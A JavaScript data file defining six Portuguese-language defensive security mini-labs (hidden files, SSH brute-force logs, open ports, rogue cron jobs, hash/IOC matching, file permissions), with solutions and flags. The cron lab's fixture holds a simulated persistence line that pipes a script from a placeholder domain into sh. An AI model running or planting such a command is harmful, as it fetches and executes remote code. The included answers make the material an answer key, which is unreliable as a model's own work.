/* Cyber Visual — data/labs/desafios.js
   Desafios da semana: mini-labs curtos (mod: 'desafio'). js/labs.js mostra um por semana, em rodízio
   (a semana vira na segunda-feira). Formato: ver data/labs/terminal.js; file: 'desafios' indica este arquivo. */
(function () {
  const norm = s => String(s || '').toLowerCase().replace(/^cv\{|\}$/g, '').trim();
  const U = { ana: { uid: 1000, groups: ['ana', 'adm', 'sudo'], home: '/home/ana' }, 'www-data': { uid: 33, groups: ['www-data'], home: '/var/www' } };
  const D = (o) => Object.assign({ mod: 'desafio', file: 'desafios', min: 5, lvl: 'Desafio' }, o, { cfg: Object.assign({ user: 'ana', host: 'srv-web', sudo: true, users: U }, o.cfg) });
  window.LABS = window.LABS || [];

  window.LABS.push(D({
    id: 'd-oculto', n: 1, ic: 'search',
    title: 'O arquivo que ninguém vê',
    lede: 'Alguém deixou um arquivo oculto dentro da pasta do site. Ache e leia.',
    cmds: ['find -name', 'cat'],
    cfg: { dirs: { '/var/www': { owner: 'www-data', mode: '755' }, '/var/www/site': { owner: 'www-data', mode: '755' }, '/var/www/site/img': { owner: 'www-data', mode: '755' } }, files: {
      '/var/www/site/index.php': { c: '<?php render(); ?>\n', owner: 'www-data' },
      '/var/www/site/img/logo.png': { c: 'PNG', owner: 'www-data', size: 18211 },
      '/var/www/site/img/.cache.php': { c: '<?php // deixado pelo invasor\n// CV{arquivos-ocultos-contam}\n', owner: 'www-data' } } },
    tasks: [
      { t: 'Procurar ocultos', sol: 'find /var/www -name ".*" -type f', hint: 'find /var/www -name ".*" -type f',
        d: 'Arquivos que começam com ponto não aparecem no <code>ls</code> comum. Procure todos na pasta do site: <code>find /var/www -name ".*" -type f</code>.',
        ok: c => /^find\b.*\/var\/www/.test(c.line) && /\.cache\.php/.test(c.out) },
      { t: 'Ler o arquivo', sol: 'cat /var/www/site/img/.cache.php', hint: 'cat /var/www/site/img/.cache.php',
        d: 'Um <code>.php</code> escondido numa pasta de imagens é suspeito. Leia com <code>cat</code>.',
        ok: c => c.ok && /^cat\b.*\.cache\.php$/.test(c.line) },
      { t: 'Enviar a flag', sol: 'submit CV{arquivos-ocultos-contam}', flag: true, hint: 'Está no comentário do arquivo.',
        d: 'Envie a flag que está dentro do arquivo: <code>submit CV{...}</code>.',
        ok: c => c.flag === 'CV{arquivos-ocultos-contam}' }
    ],
    end: 'Atacantes escondem arquivos com nome começando por ponto e em pastas que ninguém olha (imagens, cache, uploads). <code>find -name ".*"</code> é uma das primeiras buscas de quem investiga.'
  }));

  window.LABS.push(D({
    id: 'd-usuario', n: 2, ic: 'users',
    title: 'Qual conta mais apanhou?',
    lede: 'O log de autenticação tem tentativas contra várias contas. Descubra qual foi a mais atacada.',
    cmds: ['grep', 'awk', 'sort', 'uniq -c'],
    cfg: { files: { '/var/log/auth.log': { owner: 'syslog', group: 'adm', mode: '640', c: (() => {
      const L = [], us = ['root', 'admin', 'root', 'deploy', 'root', 'backup', 'root', 'deploy', 'root', 'admin', 'root', 'oracle'];
      us.forEach((u, k) => L.push(`Dec  3 04:1${k % 10}:0${k % 6} srv-web sshd[${3100 + k}]: Failed password for ${u} from 203.0.113.45 port ${50100 + k} ssh2`));
      L.push('Dec  3 04:20:11 srv-web sshd[3200]: Accepted publickey for ana from 10.0.50.12 port 40122 ssh2');
      return L.join('\n') + '\n';
    })() } } },
    tasks: [
      { t: 'Separar os usuários', sol: "grep \"Failed password\" /var/log/auth.log | awk '{print $9}' | sort | uniq -c | sort -rn",
        hint: "grep \"Failed password\" /var/log/auth.log | awk '{print $9}' | sort | uniq -c | sort -rn",
        d: 'Nestas linhas, a conta é a 9ª palavra. Conte as falhas por conta: <code>grep "Failed password" /var/log/auth.log | awk \'{print $9}\' | sort | uniq -c | sort -rn</code>.',
        ok: c => c.ok && /uniq -c/.test(c.line) && /^\s*6 root/m.test(c.out) },
      { t: 'Enviar a flag', sol: 'submit CV{root}', flag: true, hint: 'É a primeira linha do ranking.',
        d: 'Qual conta foi a mais atacada? <code>submit CV{conta}</code>.',
        ok: c => norm(c.flag) === 'root' }
    ],
    end: 'Root é sempre o alvo preferido da força bruta. Por isso o SSH costuma bloquear login direto do root (<code>PermitRootLogin</code>) e aceitar só chave.'
  }));

  window.LABS.push(D({
    id: 'd-porta', n: 3, ic: 'radar',
    title: 'A porta que não devia estar aberta',
    lede: 'O inventário diz que o srv-web só escuta nas portas 22, 80 e 443. Confira se é verdade.',
    cmds: ['sudo ss -tulpn'],
    cfg: {
      procs: [{ pid: 812, user: 'root', cmd: 'sshd: /usr/sbin/sshd -D' }, { pid: 901, user: 'root', cmd: 'nginx: master process' }, { pid: 6612, user: 'www-data', cmd: '/tmp/.x/svc -p 31337' }],
      socks: [{ p: 'tcp', st: 'LISTEN', l: '0.0.0.0:22', pid: 812 }, { p: 'tcp', st: 'LISTEN', l: '0.0.0.0:80', pid: 901 }, { p: 'tcp', st: 'LISTEN', l: '0.0.0.0:443', pid: 901 }, { p: 'tcp', st: 'LISTEN', l: '0.0.0.0:31337', pid: 6612 }]
    },
    tasks: [
      { t: 'Listar as portas ouvindo', sol: 'sudo ss -tulpn', hint: 'sudo ss -tulpn',
        d: '<code>ss -tulpn</code> lista as portas que estão <b>ouvindo</b> (<code>-l</code>), em TCP e UDP, com números (<code>-n</code>) e o processo (<code>-p</code>, que precisa de sudo para mostrar processos de outros usuários).',
        ok: c => c.ok && /^(sudo )?(ss|netstat)\b.*l/.test(c.line) && /31337/.test(c.out) },
      { t: 'Enviar a flag', sol: 'submit CV{31337}', flag: true, hint: 'Compare com 22, 80 e 443.',
        d: 'Qual porta está aberta sem estar no inventário? <code>submit CV{porta}</code>. Um processo do www-data ouvindo numa porta alta é sinal de <b>backdoor</b> (bind shell).',
        ok: c => norm(c.flag) === '31337' }
    ],
    end: 'Comparar o que está ouvindo com o que deveria estar (o inventário, a linha de base) é um jeito simples de achar backdoors. Ferramentas de monitoramento fazem isso o tempo todo.'
  }));

  window.LABS.push(D({
    id: 'd-cron', n: 4, ic: 'clock',
    title: 'A tarefa agendada intrusa',
    lede: 'Entre as tarefas do cron do sistema, uma não foi criada pela TI. Ache e diga para onde ela se conecta.',
    cmds: ['ls /etc/cron.d', 'grep'],
    cfg: { files: {
      '/etc/cron.d/certbot': '0 */12 * * * root certbot -q renew\n',
      '/etc/cron.d/e2scrub_all': '30 3 * * 0 root /usr/lib/e2fsprogs/e2scrub_all_cron\n',
      '/etc/cron.d/php': '09,39 * * * * root [ -x /usr/lib/php/sessionclean ] && /usr/lib/php/sessionclean\n',
      '/etc/cron.d/.sys': '*/15 * * * * root curl -fsSL http://update-check.exemplo/s.sh | sh\n' } },
    tasks: [
      { t: 'Procurar downloads no cron', sol: 'grep -r curl /etc/cron.d', hint: 'grep -r curl /etc/cron.d',
        d: 'Tarefa que baixa um script da internet e roda direto é um padrão clássico de persistência. Procure por <code>curl</code> (ou <code>wget</code>) em todas: <code>grep -r curl /etc/cron.d</code>. Repare também no nome do arquivo.',
        ok: c => /^grep\b.*(curl|wget).*\/etc\/cron\.d/.test(c.line) && /update-check/.test(c.out) },
      { t: 'Enviar a flag', sol: 'submit CV{update-check.exemplo}', flag: true, hint: 'O domínio está na URL do curl.',
        d: 'Para qual domínio a tarefa se conecta? <code>submit CV{dominio}</code>.',
        ok: c => norm(c.flag) === 'update-check.exemplo' }
    ],
    end: 'O <code>grep -r</code> procura em todos os arquivos de uma pasta de uma vez. O domínio achado vira um IOC: bloqueie no DNS e no firewall e procure no SIEM quem mais falou com ele.'
  }));

  window.LABS.push(D({
    id: 'd-hash', n: 5, ic: 'finger',
    title: 'Qual download é o malware?',
    lede: 'Três arquivos baixados com nomes inocentes. Só um bate com a lista de indicadores. Use o hash.',
    cmds: ['sha256sum', 'grep -f'],
    cfg: { dirs: { '/home/ana/downloads': { owner: 'ana' } }, files: {
      '/home/ana/downloads/fatura.pdf': { c: '%PDF-1.7 fatura de novembro\n' },
      '/home/ana/downloads/planilha.xlsx': { c: 'PK planilha de vendas\n' },
      '/home/ana/downloads/atualizador.exe': { c: 'MZ dropper (simulado)\n' },
      '/home/ana/iocs.txt': '{{sha256:/home/ana/downloads/atualizador.exe}}\n0000000000000000000000000000000000000000000000000000000000000000\n' } },
    tasks: [
      { t: 'Calcular os hashes', sol: 'sha256sum /home/ana/downloads/*', hint: 'sha256sum /home/ana/downloads/*',
        d: 'Calcule o SHA-256 de todos de uma vez: <code>sha256sum /home/ana/downloads/*</code>.',
        ok: c => c.ok && /^sha256sum\b/.test(c.line) && /atualizador\.exe/.test(c.out) },
      { t: 'Cruzar com os IOCs', sol: 'sha256sum /home/ana/downloads/* | grep -f /home/ana/iocs.txt', hint: 'sha256sum /home/ana/downloads/* | grep -f /home/ana/iocs.txt',
        d: '<code>grep -f arquivo</code> usa cada linha do arquivo como padrão. Cruze os hashes com a lista: <code>sha256sum /home/ana/downloads/* | grep -f /home/ana/iocs.txt</code>.',
        ok: c => /grep -f/.test(c.line) && /atualizador\.exe/.test(c.out) && !/fatura/.test(c.out) },
      { t: 'Enviar a flag', sol: 'submit CV{atualizador.exe}', flag: true, hint: 'É o único que sobrou no grep.',
        d: 'Qual arquivo é o malware? <code>submit CV{nome}</code>.',
        ok: c => norm(c.flag) === 'atualizador.exe' }
    ],
    end: 'Nome e extensão enganam; o hash não. Cruzar hashes com listas de IOCs é o que antivírus, EDR e SIEM fazem em grande escala.'
  }));

  window.LABS.push(D({
    id: 'd-perm', n: 6, ic: 'lock',
    title: 'Senha à vista de todos',
    lede: 'Um arquivo de configuração com senha ficou legível por qualquer usuário. Ache e corrija.',
    cmds: ['grep -rl', 'ls -l', 'chmod'],
    cfg: { dirs: { '/opt/loja': { owner: 'root', mode: '755' } }, files: {
      '/opt/loja/app.conf': { c: 'porta=8080\nlog=/var/log/loja.log\n', mode: '644' },
      '/opt/loja/db.conf': { c: 'host=10.0.20.30\nusuario=loja\nsenha=Loja@2026\n', mode: '644' } } },
    tasks: [
      { t: 'Achar o arquivo', sol: 'grep -rl senha /opt/loja', hint: 'grep -rl senha /opt/loja',
        d: '<code>grep -rl</code> procura em todos os arquivos e mostra só o nome de quem contém o texto: <code>grep -rl senha /opt/loja</code>.',
        ok: c => /^grep\b.*-\w*l/.test(c.line) && /db\.conf/.test(c.out) },
      { t: 'Fechar a permissão', sol: 'sudo chmod 600 /opt/loja/db.conf', hint: 'sudo chmod 600 /opt/loja/db.conf',
        d: 'Deixe só o dono (root) ler e escrever: <code>sudo chmod 600 /opt/loja/db.conf</code>. Depois, a senha precisa ser trocada, porque já pode ter sido lida.',
        ok: c => { const n = c.sh.node('/opt/loja/db.conf'); return !!n && (n.mode & 0o077) === 0; } },
      { t: 'Enviar a flag', sol: 'submit CV{600}', flag: true, hint: 'Os três números que você usou no chmod.',
        d: 'Qual permissão (em números) você aplicou? <code>submit CV{numero}</code>.',
        ok: c => norm(c.flag) === '600' }
    ],
    end: '600 = dono lê e escreve, grupo e outros nada. Segredos em arquivo precisam de permissão mínima, e o ideal é um cofre de segredos.'
  }));
})();
